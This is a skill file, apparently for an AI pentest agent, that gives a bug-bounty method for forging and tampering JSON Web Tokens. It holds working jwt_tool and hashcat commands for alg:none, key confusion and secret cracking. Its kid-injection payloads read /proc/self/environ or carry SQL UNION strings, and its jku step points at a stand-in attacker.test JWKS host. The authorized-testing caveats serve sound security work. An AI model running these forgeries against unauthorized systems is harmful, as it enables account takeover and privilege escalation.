---
name: hunt-jwt
description: 'Hunts JSON Web Token (JWT) authentication and authorization flaws on web
  apps and APIs — any Bearer token, session cookie, or header carrying a base64url
  eyJ... value. Covers the alg:none / "none" unsigned-token bypass, RS256→HS256 key
  confusion (signing an HS256 token with the public key), weak-HMAC secret cracking
  (jwt_tool, hashcat mode 16500, john), kid header injection (path traversal to a
  known file, SQLi, command injection), jku/x5u SSRF to an attacker-hosted JWKS,
  embedded JWK (cnf/jwk) self-signed keys, missing exp/nbf/aud/iss/signature validation,
  algorithm-confusion, claim tampering for privilege escalation (role/admin/user_id),
  and token replay. Use when testing a JWT-based session, decoding a token''s header
  and claims, forging or tampering a token, cracking an HMAC secret, or bypassing JWT
  auth. Activates for eyJ tokens, Authorization: Bearer headers, alg/kid/jku header
  fields, jwt_tool/hashcat runs, and JWKS endpoints.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- JWT
- JWS
- algorithm-confusion
- alg-none
- key-confusion
- kid-injection
- jku-ssrf
- HMAC-cracking
- jwt_tool
- hashcat
- privilege-escalation
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1550.001
- OWASP-A07
- OWASP-A02
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1550.001
owasp:
- A07:2021-Identification-and-Authentication-Failures
- A02:2021-Cryptographic-Failures
related_skills:
- hunt-auth-bypass
- hunt-ssrf
- hunt-idor
---
# Hunt: JSON Web Token (JWT) Attacks

## When to Use

Use this skill whenever authentication or authorization state is carried in a JWT — a
`Authorization: Bearer eyJ...` header, a session cookie, or any base64url token whose first
segment decodes to `{"alg":...,"typ":"JWT"}`. JWTs are stateless bearer credentials: if the
server trusts a token it shouldn't have, the attacker becomes whoever the claims say they are.
The high-value bugs are signature-verification failures (`alg:none`, key confusion, weak
secrets) and header-driven key resolution (`kid`, `jku`, `x5u`, embedded `jwk`) — each lets an
attacker forge a token the server accepts.

Value is highest where a forged or tampered token escalates privilege (`"role":"admin"`,
`"isAdmin":true`), impersonates another user (`sub`/`user_id` swap), or survives past intended
expiry. Priority targets:

- Custom JWT implementations and hand-rolled verification (libraries with footguns)
- APIs that fetch verification keys from a header-controlled URL (`jku`/`x5u`)
- Microservice meshes where one service issues, another verifies (mismatched validation)
- Short, guessable, or default HMAC secrets (`secret`, `changeme`, framework defaults)

**Authorization:** only test tokens issued to **you** by an in-scope target under a written
engagement. Forging credentials to access another user's account is exploitation — use only
test accounts/victim objects you provisioned, do not exfiltrate real user data, and never use a
forged admin token to alter production state beyond what proves acceptance. SSRF via `jku`/`x5u`
makes the server reach addresses you choose — confirm cloud-account scope first.

## Prerequisites

- `jwt_tool` (https://github.com/ticarpi/jwt_tool) — the workhorse for decoding, tampering,
  signing, and attack modes.
- `hashcat` (mode 16500) or `john` for HMAC secret cracking, plus `rockyou.txt`/`jwt.secrets.list`.
- An OOB listener (Burp Collaborator / interactsh) for `jku`/`x5u` SSRF confirmation.
- The target's **public key** if RS256 is in use (from `/jwks.json`, `/.well-known/jwks.json`,
  a TLS cert, or the JWT's own `jwk`/`x5c`) — required for key-confusion forging.

## The Acceptance Gate (read first — non-negotiable)

**Crafting a token proves nothing. A JWT claim is real only when the server *accepts* the forged
token and grants the access the tampered claims imply.**

**NOT confirmation:**
- You produced a token with `alg:none` or a swapped `role` — that's just base64 editing.
- The token "looks valid" / decodes cleanly — decoding never checks the signature.
- A `200` on a public endpoint that doesn't read the token — test a token-gated resource.

**IS confirmation:**
- The forged/tampered token sent to a **protected** endpoint returns the victim's data, the
  elevated capability, or a success that an unauthenticated/lower-priv request is denied.
- A baseline diff: the same request with a *deliberately broken* signature is rejected (401),
  but your forged token is accepted — proving the server honored your forgery, not that auth is
  simply off.

**Workflow:** always pair a forged-token request with two controls — (a) the original valid
token (expected accept) and (b) a token with one byte of the signature flipped (expected
reject). Claim the bug only when the forged token lands in the accepted column alongside (a),
not (b).

## Workflow

### Step 1 — Capture and decode
Pull the token from the `Authorization` header / cookie and inspect header + claims:
```bash
jwt_tool eyJhbGciOiJ...           # decode header, payload, and check common issues
# header → alg (HS256/RS256/none), kid, jku, x5u, jwk
# claims → sub, role/isAdmin, exp, iat, aud, iss
```

### Step 2 — alg:none (unsigned-token bypass)
Strip the signature and set the algorithm to a `none` variant; some verifiers accept it:
```bash
jwt_tool TOKEN -X a                       # automated alg:none (none/None/NONE/nOnE) with empty sig
```
Send each variant to a protected endpoint and check acceptance against the controls.

### Step 3 — RS256 → HS256 key confusion
If the token is RS256, the server may verify HS256 using the **public key as the HMAC secret**.
Sign a tampered payload with that public key:
```bash
# obtain the public key (jwks / cert), then:
jwt_tool TOKEN -X k -pk public.pem        # key-confusion: HMAC-sign with the RSA public key
```
Tamper a claim (`role:admin`) in the same step and verify the server accepts it.

### Step 4 — Weak-HMAC secret cracking (HS256/384/512)
If the token is HMAC-signed, try to recover the secret offline, then re-sign arbitrary claims:
```bash
hashcat -a 0 -m 16500 token.txt /usr/share/wordlists/rockyou.txt
# or
jwt_tool TOKEN -C -d jwt.secrets.list
# on a hit, forge:
jwt_tool TOKEN -S hs256 -p 'CRACKED_SECRET' -T     # tamper claims then sign
```

### Step 5 — kid header injection
`kid` selects the verification key; if it's used unsafely it becomes path traversal / SQLi /
command injection:
```jsonc
// path traversal to a predictable file whose contents become the HMAC key
{"alg":"HS256","kid":"../../../../dev/null"}   // key = empty → sign with empty secret
{"alg":"HS256","kid":"/proc/self/environ"}     // or any file with known/guessable content
// SQLi in kid lookup — return an attacker-known key value
{"alg":"HS256","kid":"x' UNION SELECT 'attacker_known_key'-- -"}
```
```bash
jwt_tool TOKEN -I -hc kid -hv "../../../../dev/null" -S hs256 -p ""
```

### Step 6 — jku / x5u SSRF to attacker JWKS
If the header points at a JWKS URL the server fetches, host your own keyset and sign with your
private key:
```jsonc
{"alg":"RS256","jku":"https://attacker.test/jwks.json"}
```
```bash
jwt_tool TOKEN -X s -ju https://attacker.test/jwks.json   # generates keypair + JWKS to host
```
Confirm the server fetches your URL (OOB callback) AND accepts the resulting token. Test
allowlist bypasses (`jku` host confusion, open-redirect, `@`/`#` tricks) — see hunt-ssrf.

### Step 7 — Embedded JWK / x5c self-signed key
Some verifiers trust a key embedded in the token header itself:
```bash
jwt_tool TOKEN -X i      # inject a self-generated jwk into the header and self-sign
```

### Step 8 — Claim-validation gaps
Even with a valid signature, check what the server *doesn't* validate:
- **exp/nbf** — replay an expired token; if accepted, no expiry check.
- **aud/iss** — a token minted for service A accepted by service B (cross-service replay).
- **sub/user_id** — swap to another user's identifier (with a valid signature path) → IDOR-class
  account access.
Tamper one claim at a time and run it through the Acceptance Gate.

## Payload / Attack Reference

```
# alg confusion         alg: none | None | NONE | nOnE   (empty signature)
# key confusion         RS256→HS256, HMAC key = server RSA public key
# weak secret           hashcat -m 16500 ; wordlists: rockyou, jwt.secrets.list
# kid injection         kid: ../../dev/null  ·  kid: /proc/self/environ  ·  kid SQLi UNION
# jku/x5u SSRF          jku: https://attacker/jwks.json  (+ host-allowlist bypasses)
# embedded jwk/x5c      self-signed key in header trusted by verifier
# claim gaps            expired exp · wrong aud/iss accepted · sub/user_id swap
# jwt_tool all-attacks  jwt_tool TOKEN -M at -t https://target/api -rc "Authorization: Bearer JWT"
```

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** A concrete, server-accepted action: "a forged token with
   `role:admin` (signed via RS256→HS256 confusion) is accepted at `/api/admin/users` and returns
   the full user list, while an unmodified user token gets 403." Crafting the token is not the
   finding — acceptance is.
2. **What does the victim lose?** Authentication integrity (impersonation/ATO), authorization
   integrity (privilege escalation), or session-lifetime guarantees (expired tokens still work).
   Name the account or capability compromised.
3. **Reproducible in 10 minutes from scratch?** The exact forge command (jwt_tool/hashcat line),
   the protected endpoint, the accept/reject controls, and a response that proves access — no
   reliance on a key/secret that has since rotated.

## Key Concepts

| Term | Definition |
|------|-----------|
| **alg:none** | Header claims the token is unsigned; a verifier that honors it accepts any forged claims |
| **Key confusion** | RS256 token verified as HS256 using the public key as the HMAC secret → attacker can sign |
| **kid injection** | The key-id header used unsafely as a file path / SQL value, steering the server to an attacker-known key |
| **jku / x5u** | Header URLs pointing at a JWKS/cert the server fetches — SSRF + attacker-controlled verification key |
| **Embedded jwk/x5c** | A key carried inside the token header; a verifier trusting it lets the token self-authenticate |
| **Claim validation gap** | Missing checks on `exp`/`aud`/`iss`/`sub` enabling replay, cross-service use, or impersonation |

## Tools & Systems

- **jwt_tool** — decode, tamper, sign, and run all-attack mode (`-M at`) against a live endpoint
- **hashcat (mode 16500) / john** — offline HMAC secret cracking
- **Burp Collaborator / interactsh** — OOB confirmation for `jku`/`x5u` SSRF fetches
- **A hosted JWKS endpoint** — serve attacker keys for `jku`/`x5u` forging

## Common Pitfalls

- **Calling a crafted token a finding.** Editing base64 isn't a vuln — the server must *accept*
  it on a protected endpoint (see the Acceptance Gate).
- **Skipping the controls.** Without a broken-signature reject baseline you can't tell a real
  signature bypass from an endpoint that ignores auth entirely.
- **Wrong public-key format for confusion.** RS256→HS256 forging is byte-sensitive — use the
  exact PEM (trailing newline matters); jwt_tool's `-X k` handles the common cases.
- **`jku` without acceptance.** An OOB hit proves SSRF, not auth bypass — you still need the
  server to accept the token signed by your hosted key.
- **Testing a token-agnostic endpoint.** A 200 on a route that never reads the JWT proves
  nothing — target an endpoint that is denied without a valid token.

## Related Skills & Chains

- **hunt-auth-bypass** — JWT forgery is a direct authentication bypass; a cracked secret or
  key-confusion forge mints admin sessions without credentials.
- **hunt-ssrf** — `jku`/`x5u` fetch an attacker URL: confirm the SSRF, then reuse hunt-ssrf's
  allowlist bypasses and cloud-metadata escalation.
- **hunt-idor** — a valid-signature `sub`/`user_id` swap is IDOR at the identity layer; combine
  with object-level IDOR for full account access.
- This is credential-driven testing — drive it from captured tokens and JWKS endpoints rather
  than search-engine dorks.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The upstream source was unavailable at authoring time;
this skill was written from established, accurate JWT-attack methodology (alg:none, RS256→HS256
key confusion, weak-HMAC cracking, kid/jku/x5u/jwk header abuse, and claim-validation gaps).*
